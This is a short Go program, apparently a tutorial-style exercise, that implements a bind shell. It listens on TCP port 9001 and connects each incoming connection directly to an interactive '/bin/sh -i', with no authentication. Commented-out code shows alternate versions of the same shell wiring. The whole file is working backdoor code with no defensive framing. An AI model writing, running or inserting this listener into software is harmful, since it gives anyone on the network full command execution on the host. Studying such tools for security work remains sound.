package main

import (
	"bufio"
	"io"
	"log"
	"net"
	"os/exec"
)

/*
*
* cmd := exec.Command("/bin/sh", "-i")
* cmd.Stdin = conn
* cmd.Stdout = conn
* if err := cmd.Run(); err != nil {
*   // Handle error
* }
*
*
*
 */

type Flusher struct {
	w *bufio.Writer
}

func NewFlusher(w io.Writer) *Flusher {
	return &Flusher{
		w: bufio.NewWriter(w),
	}
}

func (foo *Flusher) Write(b []byte) (int, error) {
	count, err := foo.w.Write(b)
	if err != nil {
		return -1, err
	}
	if err := foo.w.Flush(); err != nil {
		return -1, err
	}
	return count, err
}

func handle(conn net.Conn) {
	// Explicitly calling /bin/sh and using -i for interactive mode
	// so that we can use it for stdin and stdout.
	// For Windows use exec.Command("cmd.exe")
	cmd := exec.Command("/bin/sh", "-i")
	/*
	* cmd.Stdin = conn
	* cmd.Stdout = NewFlusher(conn)
	* if err := cmd.Run(); err != nil {
	* 	log.Fatalln(err)
	* }
	 */
	// Go's synchronous, in-memory pip can be used for
	// connecting Readers and Writers
	rp, wp := io.Pipe()
	cmd.Stdin = conn
	cmd.Stdout = wp
	go io.Copy(conn, rp)
	cmd.Run()
	conn.Close()
}

func main() {
	listener, err := net.Listen("tcp", ":9001")
	if err != nil {
		log.Fatalln("Unable to bind port")
	}
	for {
		conn, err := listener.Accept()
		if err != nil {
			log.Fatalln("Unable to accept connection")
		}
		go handle(conn)
	}
}
